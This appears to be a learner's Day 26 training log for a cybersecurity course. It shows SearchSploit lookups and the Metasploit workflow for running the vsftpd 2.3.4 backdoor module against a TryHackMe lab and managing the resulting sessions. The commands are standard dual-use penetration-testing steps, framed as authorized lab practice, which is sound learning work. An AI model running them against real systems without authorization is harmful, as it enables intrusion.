# Cybersecurity Training – Day 26

## Topic: Vulnerability Assessment and Metasploit Framework Fundamentals

### Objective
To understand how identified service versions are mapped to known vulnerabilities (`CVEs`) and learn the core workflow of the **Metasploit Framework (`msfconsole`)** in an authorized TryHackMe lab.

---

### Tasks Performed

#### Task 1 – Researching Vulnerabilities with SearchSploit
Using service versions discovered during earlier Nmap scans, we queried Kali Linux's offline Exploit-DB repository using `searchsploit`.

**Commands:**
```bash
searchsploit vsftpd 2.3.4
searchsploit -x <exploit-path>
```

**Purpose:**
* `searchsploit` – Searches local Exploit-DB archives for matching software versions.
* `-x` – Opens the exploit script/notes for inspection before use.

#### Task 2 – Initializing and Navigating Metasploit (`msfconsole`)
We started the PostgreSQL database service and launched the Metasploit Framework console.

**Commands:**
```bash
sudo systemctl start postgresql
msfconsole -q
```

**Purpose:**
* `systemctl start postgresql` – Starts the database backend used by Metasploit to store scan and host data.
* `-q` – Launches `msfconsole` quietly without displaying the ASCII banner.

#### Task 3 – Configuring and Running a Module in a Lab Environment
Inside `msfconsole`, we practiced searching for modules, inspecting required options, and validating a known lab vulnerability on our TryHackMe target machine.

**Commands:**
```text
search vsftpd
use exploit/unix/ftp/vsftpd_234_backdoor
show options
set RHOSTS <target-ip>
check
run
```

**Purpose:**
* `search` – Finds relevant exploit or auxiliary modules.
* `use` – Loads a specific module into context.
* `show options` – Lists required parameters (`RHOSTS`, `RPORT`, `LHOST`).
* `set RHOSTS` – Sets the target machine's IP address.
* `run` – Executes the configured module against the lab target.

#### Task 4 – Managing Active Sessions
After validating the lab module, we practiced listing and managing sessions cleanly inside Metasploit.

**Commands:**
```text
sessions -l
sessions -i 1
```

---

### Important Commands Practised

| Command | Purpose |
| :--- | :--- |
| `searchsploit <service>` | Searches offline Exploit-DB for known vulnerabilities |
| `msfconsole -q` | Launches the Metasploit Framework console |
| `show options` | Displays configurable parameters for an active module |
| `set RHOSTS <ip>` | Sets the target IP address in Metasploit |
| `sessions -l` | Lists active shells or sessions opened during a lab |

---

### What I Learned
1. Learned how enumeration findings (service name + exact version) map directly to known CVE vulnerabilities.
2. Practised verifying exploit code logic with **SearchSploit** before running any automated tool.
3. Understood the modular architecture of **Metasploit** (Exploits, Payloads, Auxiliary scanners, Post modules).
4. Learned how patching outdated software immediately closes critical entry points.

---

### Conclusion
On Day 26, I learned the structured workflow of vulnerability assessment using SearchSploit and Metasploit. Completing the TryHackMe lab demonstrated the end-to-end link between service enumeration, vulnerability identification, and remediation.

> **Note:** All exploitation exercises were performed strictly against designated TryHackMe training virtual machines.
